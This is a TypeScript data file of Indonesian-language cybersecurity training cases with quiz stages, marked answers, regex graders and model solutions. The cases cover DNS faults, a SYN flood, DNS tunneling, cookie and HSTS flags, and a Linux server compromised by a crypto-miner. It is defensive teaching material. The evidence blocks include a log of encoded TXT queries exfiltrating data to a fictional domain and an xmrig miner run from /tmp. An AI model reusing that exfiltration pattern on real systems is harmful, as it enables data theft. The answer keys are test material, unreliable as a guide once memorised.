import type { CaseStudy } from "./cases"
import { CYBER_CASES_B } from "./cases-cyber-b"
import { CYBER_CASES_C } from "./cases-cyber-c"

/* Studi kasus jalur Keamanan Siber: course 1-30 di file ini
   (Fase Studi Kasus 1), course 31-60 di cases-cyber-b.ts
   (Fase Studi Kasus 2), course 61-90 di cases-cyber-c.ts
   (Fase Studi Kasus 3, penutup). Seluruh 90 course punya
   studi kasus.
   Semua organisasi dan angka fiktif realistis konteks Indonesia;
   pembahasan defensif dan referensi resmi memakai refs course
   masing-masing. */

const CYBER_CASES_A: Record<number, CaseStudy> = {
  1: {
    judul: "Audit pertama: semua orang admin, tidak ada yang tahu asetnya",
    org: "Perusahaan logistik fiktif di Bekasi, 60 karyawan",
    latar: [
      "Perusahaan logistik baru pertama kali diaudit keamanan setelah hampir tertipu email palsu yang meminta transfer. Temuannya mendasar: tidak ada daftar aset, semua staf gudang memakai satu akun admin bersama, backup hanya di server yang sama, dan kata sandi Wi-Fi ditempel di dinding ruang tunggu tamu.",
      "Direksi bertanya harus mulai dari mana dengan anggaran terbatas. Kamu diminta memprioritaskan memakai CIA triad, least privilege, dan defense in depth, bukan membeli alat termahal.",
    ],
    masalah:
      "Tanpa inventaris aset dan dengan akses bersama, perusahaan tidak tahu apa yang dilindungi dan siapa melakukan apa. Prioritas perbaikan harus berurutan dan masuk akal untuk anggaran kecil.",
    bukti: [
      {
        judul: "Temuan audit",
        tabel: {
          kolom: ["Temuan", "Risiko utama"],
          baris: [
            ["Tidak ada daftar aset dan pemiliknya", "Tidak tahu apa yang kritis dan siapa bertanggung jawab"],
            ["Satu akun admin dipakai 14 staf gudang", "Tidak ada akuntabilitas, least privilege dilanggar"],
            ["Backup hanya di server yang sama", "Ransomware/kebakaran menghapus data dan backup sekaligus (availability)"],
            ["Kata sandi Wi-Fi kantor di ruang tunggu", "Tamu masuk jaringan internal yang sama dengan server"],
          ],
        },
      },
      {
        judul: "Kejadian pemicu",
        isi: `Email mengaku dari direktur meminta transfer mendesak ke rekening baru.
Staf keuangan hampir membayar; ketahuan karena nomor rekening berbeda.
Tidak ada prosedur verifikasi perubahan rekening.`,
      },
    ],
    tahapan: [
      {
        kind: "urut",
        judul: "Tahap 1 · Urutan fondasi keamanan",
        soal: "Urutkan langkah fondasi yang harus didahulukan perusahaan ini.",
        langkah: [
          "Inventaris aset dan data kritis beserta pemilik dan tingkat kepentingannya",
          "Akun pribadi per karyawan dengan hak seminimal mungkin, MFA untuk email dan sistem keuangan",
          "Backup terpisah dari server (3-2-1) dan uji restore berkala",
          "Prosedur verifikasi transfer dan perubahan rekening lewat kanal kedua",
        ],
        bahas: "Kamu tidak bisa melindungi yang tidak kamu ketahui. Setelah aset jelas, identitas dan hak akses diperbaiki, lalu ketersediaan data dan prosedur anti-penipuan. Alat canggih datang setelah fondasi ini.",
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Akun admin bersama",
        soal: "Kenapa akun admin bersama 14 orang adalah masalah serius meski semua staf dipercaya?",
        opsi: [
          {
            teks: "Tidak ada akuntabilitas saat terjadi kesalahan atau penyalahgunaan, haknya jauh melebihi kebutuhan, dan satu kata sandi bocor membuka semuanya.",
            benar: true,
            bahas: "Least privilege dan akuntabilitas adalah kontrol dasar. Kepercayaan pada orang tidak menggantikan kemampuan menelusuri siapa melakukan apa.",
          },
          {
            teks: "Akun bersama membuat server lebih lambat.",
            bahas: "Dampak performa bukan isu utamanya; akuntabilitas dan luas hak akses yang jadi masalah.",
          },
          {
            teks: "Admin bersama melanggar aturan penamaan akun.",
            bahas: "Bukan soal nama, melainkan hak berlebih dan tidak adanya jejak per orang.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Defense in depth untuk email penipuan",
        soal: "Lapisan pertahanan mana yang paling tepat untuk mencegah transfer akibat email palsu terulang?",
        opsi: [
          {
            teks: "Kombinasi: filter email dan DMARC, MFA, pelatihan mengenali penipuan, dan prosedur verifikasi kanal kedua untuk transfer serta perubahan rekening.",
            benar: true,
            bahas: "Defense in depth berarti kegagalan satu lapisan ditahan lapisan lain. Prosedur verifikasi adalah lapisan terakhir yang menghentikan uang keluar meski email lolos semua filter.",
          },
          {
            teks: "Cukup blokir semua email dari luar perusahaan.",
            bahas: "Tidak realistis untuk bisnis dan tetap tidak menghentikan penipuan dari akun internal yang diambil alih.",
          },
          {
            teks: "Beli antivirus termahal untuk semua komputer.",
            bahas: "Antivirus tidak menghentikan staf yang ditipu untuk mentransfer secara sukarela.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Tidak ada fondasi: aset tidak terinventaris, identitas bersama dengan hak berlebih, backup satu titik gagal, dan tidak ada prosedur verifikasi keuangan.",
      langkah: [
        "Inventaris aset/data, klasifikasikan, tetapkan pemilik.",
        "Akun pribadi, least privilege, MFA email dan keuangan, pisahkan Wi-Fi tamu dari jaringan internal.",
        "Backup 3-2-1 dengan uji restore terjadwal.",
        "Prosedur verifikasi transfer kanal kedua dan pelatihan anti-phishing singkat berkala.",
        "Tinjau ulang triwulanan: akses, backup, dan insiden hampir terjadi.",
      ],
      hasil:
        "Dalam tiga bulan fiktif, percobaan penipuan berikutnya berhenti di prosedur verifikasi, restore backup teruji 2 jam, dan audit ulang menutup temuan fondasi.",
      pelajaran: [
        "CIA triad membantu memprioritaskan: kerahasiaan, integritas, ketersediaan aset yang paling kritis dulu.",
        "Least privilege dan akuntabilitas adalah kontrol murah berdampak besar.",
        "Defense in depth menggabungkan teknologi, identitas, dan prosedur manusia.",
      ],
    },
  },

  2: {
    judul: "Kantor cabang bisa ping gateway, tidak bisa buka apa pun",
    org: "Kantor cabang distributor fiktif di Purwokerto",
    latar: [
      "Sejak router diganti, laptop staf cabang bisa mengakses printer lokal dan ping gateway, tetapi tidak bisa membuka website maupun aplikasi pusat. Tim awalnya menyalahkan ISP. Pemeriksaan menunjukkan ping ke 8.8.8.8 berhasil, tetapi nslookup gagal total.",
      "Konfigurasi DHCP baru ternyata membagikan alamat server DNS lama yang sudah dimatikan bulan lalu.",
    ],
    masalah:
      "Gejala harus dibaca per lapis jaringan: konektivitas IP jalan, resolusi nama gagal. Kamu harus membuktikan lapis mana yang rusak sebelum mengganti perangkat.",
    bukti: [
      {
        judul: "Hasil pemeriksaan dari laptop staf",
        isi: `IP laptop: 192.168.10.23/26, gateway 192.168.10.1
Ping 192.168.10.1 (gateway): berhasil
Ping printer 192.168.10.50: berhasil
Ping 8.8.8.8: berhasil
nslookup aplikasi.contoh.id: gagal, server DNS tidak merespons
Server DNS dari DHCP: 192.168.10.5 (sudah dimatikan)`,
      },
      {
        judul: "Subnet kantor cabang",
        tabel: {
          kolom: ["Hal", "Nilai"],
          baris: [
            ["Jaringan", "192.168.10.0/26 (62 host)"],
            ["Gateway", "192.168.10.1"],
            ["Printer", "192.168.10.50"],
            ["DNS yang dibagikan DHCP", "192.168.10.5 (mati)"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Lapis mana yang rusak",
        soal: "Dari bukti di atas, kesimpulan diagnosis yang benar?",
        opsi: [
          {
            teks: "Konektivitas IP lokal dan internet jalan (ping gateway dan 8.8.8.8 berhasil); yang rusak resolusi DNS karena server DNS dari DHCP sudah mati.",
            benar: true,
            bahas: "Ping berbasis IP membuktikan jalur jaringan hidup. Kegagalan hanya pada penerjemahan nama, jadi perbaikannya di konfigurasi DNS/DHCP, bukan ISP atau router.",
          },
          {
            teks: "ISP putus, karena website tidak bisa dibuka.",
            bahas: "Ping 8.8.8.8 berhasil membuktikan internet terjangkau. Browser gagal karena nama tidak ter-resolve.",
          },
          {
            teks: "Subnet /26 terlalu kecil sehingga laptop kehabisan alamat.",
            bahas: "Laptop mendapat IP dan bisa ping lokal. /26 memberi 62 host, cukup untuk cabang ini.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan diagnosis jaringan",
        soal: "Urutkan langkah diagnosis yang efisien untuk gejala seperti ini.",
        langkah: [
          "Periksa alamat IP, subnet mask, dan gateway yang diterima perangkat",
          "Ping gateway untuk membuktikan jaringan lokal",
          "Ping alamat IP publik untuk membuktikan jalur internet",
          "Uji resolusi DNS (nslookup) dan periksa server DNS dari DHCP",
        ],
        bahas: "Diagnosis dari lapis bawah ke atas mengisolasi masalah tanpa menebak: lokal, internet, lalu nama. Setiap langkah membagi kemungkinan menjadi dua.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Perbaikan dan pencegahan",
        soal: "Perbaikan yang benar dan tahan lama?",
        opsi: [
          {
            teks: "Perbarui opsi DNS di DHCP ke resolver yang hidup (dua alamat), dokumentasikan perubahan router, dan pantau resolusi DNS sebagai health check.",
            benar: true,
            bahas: "Memperbaiki sumber konfigurasi (DHCP) menyembuhkan semua perangkat sekaligus. Dua resolver dan pemantauan mencegah pengulangan diam-diam.",
          },
          {
            teks: "Atur DNS manual di setiap laptop staf.",
            bahas: "Bekerja sesaat, tetapi tidak terkelola dan akan kembali kacau pada perangkat baru.",
          },
          {
            teks: "Ganti router dengan model yang lebih mahal.",
            bahas: "Perangkat bukan penyebabnya; konfigurasinya yang menunjuk server mati.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "DHCP membagikan server DNS yang sudah dimatikan, sehingga resolusi nama gagal meski konektivitas IP sehat.",
      langkah: [
        "Perbarui opsi DNS DHCP ke dua resolver aktif dan perbarui lease perangkat.",
        "Dokumentasikan konfigurasi router dan perubahan infrastruktur dalam catatan yang bisa diakses tim.",
        "Health check berkala: ping gateway, ping IP publik, dan query DNS contoh.",
        "Pisahkan jaringan tamu/IoT dari jaringan staf dengan VLAN dan aturan firewall.",
      ],
      hasil:
        "Akses aplikasi pusat pulih dalam hitungan menit setelah lease diperbarui, dan health check DNS menangkap konfigurasi basi berikutnya sebelum pengguna melapor.",
      pelajaran: [
        "Baca gejala per lapis: IP jalan tetapi nama gagal berarti DNS.",
        "Konfigurasi terpusat (DHCP) adalah titik perbaikan sekaligus titik kegagalan.",
        "Dokumentasi perubahan mencegah server mati tetap dirujuk berbulan-bulan.",
      ],
    },
  },

  3: {
    judul: "Ribuan SYN tanpa ACK: serangan atau konfigurasi?",
    org: "Penyedia hosting kecil fiktif di Jakarta",
    latar: [
      "Server web pelanggan melambat dan antrean koneksi setengah terbuka membengkak. Capture menunjukkan ribuan paket SYN dari alamat IP yang berubah-ubah ke port 80, tanpa ACK lanjutan dan tanpa data. Koneksi sah dari pelanggan ikut tertunda karena backlog penuh.",
      "Tim harus membedakan serangan SYN flood dari masalah konfigurasi, lalu memilih mitigasi yang tidak memutus pelanggan sah.",
    ],
    masalah:
      "Pola handshake TCP yang tidak pernah selesai membanjiri backlog server. Kamu harus membaca capture dan memilih pertahanan yang tepat.",
    bukti: [
      {
        judul: "Potongan capture lalu lintas",
        isi: `10.0.0.5:52341 -> 103.10.20.30:443 SYN
103.10.20.30:443 -> 10.0.0.5:52341 SYN-ACK
10.0.0.5:52341 -> 103.10.20.30:443 ACK        (koneksi sah)
... 48.000 SYN dari alamat acak ke port 80 dalam 5 menit,
    tidak ada ACK, tidak ada data, SYN-ACK tidak pernah dijawab ...`,
      },
      {
        judul: "Kondisi server",
        tabel: {
          kolom: ["Metrik", "Normal", "Saat kejadian"],
          baris: [
            ["Koneksi setengah terbuka (SYN-RECV)", "±20", "±16.000"],
            ["Backlog listen", "4.096", "Penuh, koneksi sah ditolak"],
            ["CPU", "25%", "70%"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Membaca pola handshake",
        soal: "Pola ribuan SYN dari alamat acak tanpa ACK menunjukkan apa?",
        opsi: [
          {
            teks: "SYN flood dengan alamat sumber palsu (spoofed): server menyimpan state setengah terbuka untuk klien yang tidak pernah menyelesaikan handshake tiga langkah.",
            benar: true,
            bahas: "Handshake TCP normal adalah SYN, SYN-ACK, ACK. SYN tanpa ACK lanjutan dari alamat acak adalah ciri SYN flood yang menghabiskan backlog dan memori state.",
          },
          {
            teks: "Pelanggan sah yang koneksinya lambat menyelesaikan handshake.",
            bahas: "Klien sah menyelesaikan ACK dan mengirim data. Alamat acak tanpa ACK sama sekali adalah pola serangan.",
          },
          {
            teks: "Server salah mengkonfigurasi port 80.",
            bahas: "Port menerima SYN dengan benar; masalahnya volume SYN palsu, bukan konfigurasi port.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · Mitigasi yang tidak memutus pelanggan",
        soal: "Mitigasi pertama yang paling tepat di server Linux?",
        opsi: [
          {
            teks: "Aktifkan SYN cookies dan naikkan backlog secara wajar, batasi laju SYN per sumber di firewall, dan eskalasi ke penyedia upstream/CDN bila volume melebihi kapasitas link.",
            benar: true,
            bahas: "SYN cookies membuat server tidak menyimpan state sampai ACK sah datang, sehingga flood kehilangan daya rusaknya. Rate limiting dan mitigasi upstream menangani volume yang lebih besar dari link.",
          },
          {
            teks: "Blokir semua alamat IP yang mengirim SYN ke port 80.",
            bahas: "Alamatnya palsu dan berubah; memblokirnya tidak menghentikan serangan dan bisa memblokir pelanggan sah yang alamatnya dipalsukan.",
          },
          {
            teks: "Matikan port 80 dan paksa semua ke 443.",
            bahas: "Serangan bisa pindah port. Masalahnya pola handshake, bukan port tertentu.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 3 · Urutan penanganan serangan",
        soal: "Urutkan langkah penanganan SYN flood ini.",
        langkah: [
          "Konfirmasi pola dari capture dan metrik SYN-RECV, catat waktu mulai dan volume",
          "Aktifkan SYN cookies dan rate limiting SYN di host/firewall",
          "Hubungi upstream/CDN untuk mitigasi volumetrik bila link jenuh",
          "Pantau pemulihan koneksi sah dan dokumentasikan sebagai runbook DDoS",
        ],
        bahas: "Konfirmasi dulu agar tidak salah mitigasi, lindungi host, eskalasi volume ke upstream, lalu jadikan runbook. Urutan ini menjaga pelanggan sah tetap terlayani selama serangan.",
      },
    ],
    pembahasan: {
      akar: "SYN flood beralamat palsu menghabiskan backlog koneksi setengah terbuka, sehingga koneksi sah tidak mendapat tempat.",
      langkah: [
        "SYN cookies aktif permanen, backlog dan timeout SYN-RECV ditinjau.",
        "Rate limiting dan pembatasan koneksi setengah terbuka di firewall.",
        "Layanan di belakang CDN/reverse proxy dengan mitigasi DDoS untuk serangan volumetrik.",
        "Alert pada lonjakan SYN-RECV dan penolakan koneksi, runbook eskalasi upstream.",
        "Uji ketahanan secara berkala di lingkungan terkendali, bukan di produksi pelanggan.",
      ],
      hasil:
        "Koneksi sah fiktif kembali normal meski SYN palsu terus datang, dan runbook membuat kejadian berikutnya ditangani dalam hitungan menit.",
      pelajaran: [
        "Handshake tiga langkah adalah titik lemah yang dikenal; SYN cookies adalah jawaban standarnya.",
        "Alamat sumber palsu membuat pemblokiran per IP tidak efektif untuk flood.",
        "Mitigasi volumetrik hidup di upstream; host hanya bisa menahan sebagian.",
      ],
    },
  },

  4: {
    judul: "Query TXT aneh: data keluar lewat DNS",
    org: "Kantor akuntansi fiktif di Semarang",
    latar: [
      "Pemantauan DNS menemukan satu server internal mengirim 2.400 query TXT dalam 10 menit ke domain asing yang tidak dikenal, dengan subdomain panjang tampak acak seperti hasil encoding. Query normal kantor hanya A/AAAA ke resolver resmi.",
      "Tim harus menilai apakah ini tunneling/exfiltrasi, menghentikannya, dan menentukan data apa yang mungkin keluar, tanpa langsung mematikan server yang dipakai operasional.",
    ],
    masalah:
      "DNS dipakai sebagai saluran data keluar yang menyelinap melewati firewall. Kamu harus membaca buktinya dan merespons secara defensif.",
    bukti: [
      {
        judul: "Log query DNS server internal",
        isi: `09.01 A    www.bank-contoh.id -> 103.10.20.30 (TTL 300)
09.02 TXT  aGVsbG8td29ybGQ.data-asing.net
09.02 TXT  dGhpcy1pcw1kYXRh.data-asing.net
09.03 TXT  ZXhmaWx0cmF0aW9u.data-asing.net
(2.400 query TXT serupa dalam 10 menit dari satu server)`,
      },
      {
        judul: "Konteks jaringan",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Resolver resmi kantor", "Ada, tetapi server boleh query DNS langsung ke internet"],
            ["Firewall keluar", "Port 53 UDP/TCP terbuka untuk semua host"],
            ["Server sumber", "Server file akuntansi, data klien sensitif"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Membaca pola tunneling",
        soal: "Kenapa pola query ini mengarah ke DNS tunneling/exfiltrasi?",
        opsi: [
          {
            teks: "Subdomain panjang tampak ter-encode, volume TXT sangat tinggi ke satu domain asing, dari server berisi data sensitif: data disembunyikan di nama yang di-query dan jawaban TXT.",
            benar: true,
            bahas: "DNS tunneling meng-encode data ke subdomain dan menerima perintah/data lewat record TXT. Volume dan bentuk query jauh dari pola resolusi normal.",
          },
          {
            teks: "Query TXT selalu berbahaya dan harus diblokir semua.",
            bahas: "TXT punya pemakaian sah (SPF, verifikasi domain). Yang mencurigakan adalah pola, volume, dan tujuannya.",
          },
          {
            teks: "Ini pasti pembaruan perangkat lunak yang memeriksa lisensi.",
            bahas: "Pemeriksaan lisensi tidak mengirim ribuan subdomain ter-encode ke domain asing dalam 10 menit.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan respons defensif",
        soal: "Urutkan langkah respons terhadap dugaan exfiltrasi DNS ini.",
        langkah: [
          "Blokir domain asing dan paksa semua DNS lewat resolver internal yang dicatat",
          "Isolasi server sumber dari jaringan sambil menjaga bukti (log, proses, koneksi)",
          "Investigasi proses penyebab dan data apa yang mungkin keluar, libatkan pemilik data klien",
          "Bersihkan server, rotasi kredensial terkait, dan pasang deteksi anomali DNS permanen",
        ],
        bahas: "Hentikan saluran keluar dan jaga bukti sebelum membersihkan. Investigasi menentukan dampak dan kewajiban pemberitahuan, baru pemulihan dan deteksi permanen.",
      },
      {
        kind: "pilih",
        judul: "Tahap 3 · Pencegahan arsitektural",
        soal: "Kontrol jaringan mana yang paling efektif mencegah tunneling serupa?",
        opsi: [
          {
            teks: "Hanya resolver internal yang boleh query DNS ke internet; host lain diblokir port 53 keluar, resolver mencatat dan memfilter domain serta membatasi TXT yang tidak wajar.",
            benar: true,
            bahas: "Memusatkan DNS menciptakan titik kontrol dan visibilitas. Tanpa itu, setiap host bisa membangun saluran keluar sendiri yang tidak terlihat.",
          },
          {
            teks: "Blokir domain data-asing.net saja.",
            bahas: "Penyerang berganti domain dalam hitungan menit. Kontrolnya harus pada jalurnya, bukan satu nama.",
          },
          {
            teks: "Matikan DNS di seluruh kantor.",
            bahas: "Operasional berhenti dan pengguna akan mencari jalan pintas yang lebih tidak terkendali.",
          },
        ],
      },
    ],
    pembahasan: {
      akar: "Semua host boleh query DNS langsung ke internet tanpa pencatatan, sehingga malware di server file membangun saluran exfiltrasi lewat query TXT ter-encode.",
      langkah: [
        "Blokir domain dan paksa DNS lewat resolver internal; blokir port 53 keluar dari host lain, termasuk DoH yang tidak dikenal.",
        "Isolasi dan forensik server sumber, tentukan proses dan data terdampak.",
        "Bangun ulang server dari sumber bersih, rotasi kredensial, perbarui antivirus/EDR.",
        "Deteksi anomali DNS: volume TXT, panjang subdomain, domain baru, entropi tinggi.",
        "Nilai kewajiban pemberitahuan ke klien berdasarkan data yang terbukti keluar.",
      ],
      hasil:
        "Saluran keluar tertutup pada jam yang sama, server dibangun ulang, dan anomali DNS berikutnya memicu alert sebelum mencapai ribuan query.",
      pelajaran: [
        "DNS adalah saluran data; perlakukan seperti jalur keluar lain yang harus dikontrol dan dicatat.",
        "Pola dan volume query lebih berbicara daripada satu query tunggal.",
        "Menjaga bukti sebelum membersihkan menentukan kemampuan menilai dampak.",
      ],
    },
  },

  5: {
    judul: "Cookie sesi tanpa flag, halaman login bisa diturunkan ke HTTP",
    org: "Toko online fiktif di Surabaya",
    latar: [
      "Audit respons HTTP toko online menemukan cookie sesi tanpa Secure dan HttpOnly, tidak ada header HSTS, dan aksi hapus akun memakai tautan GET. Situs memang punya HTTPS, tetapi pengunjung yang mengetik alamat tanpa skema pertama kali masuk lewat HTTP dan bisa diarahkan penyerang di Wi-Fi publik.",
      "Sesi juga tidak berubah setelah login, membuka peluang session fixation.",
    ],
    masalah:
      "Transport dan cookie tidak dilindungi sebagaimana mestinya. Kamu harus membaca respons HTTP dan memilih perbaikan yang benar.",
    bukti: [
      {
        judul: "Respons HTTP saat login",
        isi: `HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: sesi=9f2ac41bd7; Path=/
(tidak ada Strict-Transport-Security)
Form hapus akun: tautan GET /hapus-akun?id=5`,
      },
      {
        judul: "Perilaku sesi",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["Cookie sesi sebelum dan sesudah login", "Sama persis (tidak dirotasi)"],
            ["Akses HTTP polos", "Dilayani, tidak diarahkan ke HTTPS"],
            ["Sertifikat TLS", "Valid, tetapi tidak ada HSTS"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Risiko cookie tanpa flag",
        soal: "Apa risiko Set-Cookie sesi tanpa Secure dan HttpOnly?",
        opsi: [
          {
            teks: "Tanpa Secure cookie bisa terkirim lewat HTTP polos dan disadap; tanpa HttpOnly cookie bisa dibaca JavaScript sehingga XSS berubah menjadi pencurian sesi.",
            benar: true,
            bahas: "Secure membatasi cookie hanya ke HTTPS, HttpOnly menyembunyikannya dari JavaScript, SameSite membatasi pengiriman lintas situs. Ketiganya lapisan berbeda untuk sesi.",
          },
          {
            teks: "Cookie tanpa flag membuat halaman lebih lambat.",
            bahas: "Dampaknya keamanan sesi, bukan performa.",
          },
          {
            teks: "Flag hanya diperlukan untuk cookie iklan.",
            bahas: "Justru cookie sesi yang paling wajib dilindungi flag.",
          },
        ],
      },
      {
        kind: "pilih",
        judul: "Tahap 2 · HSTS dan penurunan ke HTTP",
        soal: "Kenapa sertifikat valid saja belum cukup tanpa HSTS dan redirect HTTPS?",
        opsi: [
          {
            teks: "Kunjungan pertama lewat HTTP bisa diserang di tengah jalan sebelum redirect; HSTS memerintahkan browser selalu memakai HTTPS untuk domain itu setelah kunjungan aman pertama.",
            benar: true,
            bahas: "TLS melindungi koneksi yang sudah HTTPS. HSTS menutup celah penurunan (downgrade) dengan mengingat kebijakan di browser, idealnya dengan preload untuk perlindungan kunjungan pertama.",
          },
          {
            teks: "HSTS mempercepat TLS handshake.",
            bahas: "HSTS adalah kebijakan skema, bukan optimasi kecepatan.",
          },
          {
            teks: "Tanpa HSTS sertifikat dianggap tidak valid browser.",
            bahas: "Sertifikat tetap valid; yang hilang adalah jaminan browser tidak turun ke HTTP.",
          },
        ],
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Tulis header yang benar",
        soal: "Tulis header respons yang benar: Set-Cookie sesi dengan Secure, HttpOnly, SameSite=Lax, Path=/, dan header Strict-Transport-Security satu tahun termasuk subdomain.",
        lang: "HTTP",
        starter: `Set-Cookie: sesi=9f2ac41bd7; Path=/`,
        checks: [
          { label: "Cookie dengan Secure", pattern: "Set-Cookie:[^\\n]*Secure", flags: "i" },
          { label: "Cookie dengan HttpOnly", pattern: "Set-Cookie:[^\\n]*HttpOnly", flags: "i" },
          { label: "SameSite=Lax atau Strict", pattern: "SameSite=(Lax|Strict)", flags: "i" },
          { label: "HSTS max-age 31536000 includeSubDomains", pattern: "Strict-Transport-Security:\\s*max-age=31536000[^\\n]*includeSubDomains", flags: "i" },
        ],
        hint: "Set-Cookie: sesi=...; Path=/; Secure; HttpOnly; SameSite=Lax lalu Strict-Transport-Security: max-age=31536000; includeSubDomains.",
        solusi: `Set-Cookie: sesi=9f2ac41bd7; Path=/; Secure; HttpOnly; SameSite=Lax
Strict-Transport-Security: max-age=31536000; includeSubDomains`,
        bahas: "Cookie sesi kini hanya berjalan di HTTPS, tidak terbaca JavaScript, dan dibatasi lintas situs. HSTS mengunci browser ke HTTPS untuk domain dan subdomainnya.",
      },
    ],
    pembahasan: {
      akar: "HTTPS tersedia tetapi tidak dipaksakan, cookie sesi tidak dilindungi flag, sesi tidak dirotasi setelah login, dan aksi destruktif memakai GET.",
      langkah: [
        "Redirect HTTP ke HTTPS dan HSTS max-age panjang includeSubDomains, pertimbangkan preload.",
        "Cookie sesi Secure, HttpOnly, SameSite=Lax (Strict untuk area admin).",
        "Rotasi ID sesi setelah login dan perubahan hak akses.",
        "Hapus akun menjadi POST/DELETE dengan token anti-CSRF dan konfirmasi ulang password.",
        "Header keamanan lain: CSP, X-Content-Type-Options, Referrer-Policy, dan pemindaian berkala.",
      ],
      hasil:
        "Pemindaian ulang fiktif bersih dari temuan transport dan cookie, dan sesi curian lewat HTTP polos tidak lagi mungkin.",
      pelajaran: [
        "Punya HTTPS berbeda dengan memaksakan HTTPS di mana-mana.",
        "Flag cookie adalah lapisan murah yang menutup kelas serangan utuh.",
        "Method GET tidak boleh mengubah keadaan, apalagi menghapus akun.",
      ],
    },
  },

  6: {
    judul: "Server Linux lambat: miner di /tmp dan kunci privat terbuka",
    org: "Kantor jasa desain fiktif di Bandung, satu server Linux",
    latar: [
      "Server file dan web kantor tiba-tiba lambat. Pemeriksaan menunjukkan proses tidak dikenal dari /tmp memakai 98% CPU, berkas kunci privat bisa dibaca semua pengguna, dan config web bisa ditulis siapa saja. Tidak ada yang ingat memasang proses itu.",
      "Server juga belum diperbarui berbulan-bulan dan login SSH memakai password dari internet.",
    ],
    masalah:
      "Indikasi kompromi nyata, bukan sekadar server lambat. Kamu harus membaca bukti, menahan dampak, dan memulihkan dengan benar.",
    bukti: [
      {
        judul: "Keluaran pemeriksaan",
        isi: `$ ps aux | sort -k3 -r | head
www-data  2214  98.0  /tmp/.cache/xmrig
$ ls -l /home/budi/kunci.pem
-rw-r--r-- 1 budi budi kunci.pem
$ ls -l /var/www/html/config.php
-rwxrwxrwx 1 root root config.php`,
      },
      {
        judul: "Kondisi server",
        tabel: {
          kolom: ["Hal", "Kondisi"],
          baris: [
            ["SSH", "Password login terbuka ke internet"],
            ["Pembaruan", "Terakhir 7 bulan lalu"],
            ["Backup", "Ada, mingguan, belum pernah diuji restore"],
          ],
        },
      },
    ],
    tahapan: [
      {
        kind: "pilih",
        judul: "Tahap 1 · Membaca bukti kompromi",
        soal: "Kesimpulan paling tepat dari bukti di atas?",
        opsi: [
          {
            teks: "Server kemungkinan terkompromi: miner berjalan sebagai www-data dari /tmp, izin berkas longgar membuka kunci privat dan config, dan SSH password terbuka adalah jalur masuk yang masuk akal.",
            benar: true,
            bahas: "Miner dari direktori tersembunyi bukan perangkat lunak sah kantor desain. Izin 644 pada kunci privat dan 777 pada config memperluas dampak kompromi apa pun jalur masuk awalnya.",
          },
          {
            teks: "Server hanya kekurangan RAM sehingga CPU tinggi.",
            bahas: "Proses miner bernama xmrig dari /tmp bukan gejala kekurangan RAM.",
          },
          {
            teks: "Izin berkas longgar tidak masalah di server internal.",
            bahas: "Server ini terhubung internet dan sudah menunjukkan kompromi; izin longgar mempermudah pergerakan penyerang.",
          },
        ],
      },
      {
        kind: "urut",
        judul: "Tahap 2 · Urutan respons kompromi server",
        soal: "Urutkan langkah respons terhadap server yang terkompromi ini.",
        langkah: [
          "Isolasi server dari internet sambil menjaga bukti log dan daftar proses",
          "Tentukan jalur masuk dan rentang waktu kompromi dari log auth dan web",
          "Bangun ulang server dari sumber bersih, jangan sekadar menghapus miner",
          "Rotasi semua kredensial dan kunci, perketat izin berkas, SSH hanya kunci dan terbatas sumbernya",
        ],
        bahas: "Menghapus miner tanpa membangun ulang meninggalkan pintu belakang yang tidak terlihat. Isolasi dan bukti dulu, lalu pemulihan bersih dan pengerasan.",
      },
      {
        kind: "kode",
        judul: "Tahap 3 · Perbaiki izin berkas sensitif",
        soal: "Tulis perintah chmod yang benar: kunci.pem hanya bisa dibaca pemilik (600), config.php dibaca pemilik dan grup web (640).",
        lang: "Bash",
        starter: `# tulis dua perintah chmod di sini
chmod 777 /var/www/html/config.php`,
        checks: [
          { label: "chmod 600 untuk kunci.pem", pattern: "chmod\\s+600\\s+\\S*kunci\\.pem" },
          { label: "chmod 640 untuk config.php", pattern: "chmod\\s+640\\s+\\S*config\\.php" },
        ],
        hint: "chmod 600 /home/budi/kunci.pem dan chmod 640 /var/www/html/config.php.",
        solusi: `chmod 600 /home/budi/kunci.pem
chmod 640 /var/www/html/config.php`,
        bahas: "Kunci privat hanya untuk pemiliknya; config dibaca grup web tanpa hak tulis untuk semua orang. Izin seminimal mungkin adalah least privilege di level berkas.",
      },
    ],
    pembahasan: {
      akar: "Server tidak diperbarui, SSH password terbuka ke internet, dan izin berkas longgar; penyerang masuk dan memasang miner serta berpotensi membaca kunci dan config.",
      langkah: [
        "Isolasi, jaga bukti, tentukan jalur masuk dan dampak.",
        "Bangun ulang dari image bersih, pulihkan data dari backup teruji sebelum kompromi.",
        "Rotasi password, kunci SSH, dan rahasia aplikasi; anggap kunci lama bocor.",
        "SSH hanya autentikasi kunci, batasi sumber, fail2ban/rate limit, pembaruan otomatis keamanan.",
        "Izin berkas seminimal mungkin, audit SUID dan cron, pemantauan proses dan CPU.",
      ],
      hasil:
        "Server fiktif kembali normal setelah dibangun ulang, miner hilang beserta jalur masuknya, dan alert CPU/proses asing terpasang.",
      pelajaran: [
        "Miner adalah gejala; kompromi adalah penyakitnya. Bangun ulang, bukan tambal.",
        "Izin berkas adalah kontrol keamanan, bukan formalitas.",
        "SSH password terbuka ke internet adalah undangan brute force.",
      ],
    },
  },

  7: {
    judul: "Audit pengerasan Linux: root login, sudo bebas, cron asing",
    org: "Server aplikasi fiktif pemerintah daerah kecil di Jawa Tengah",
    latar: [
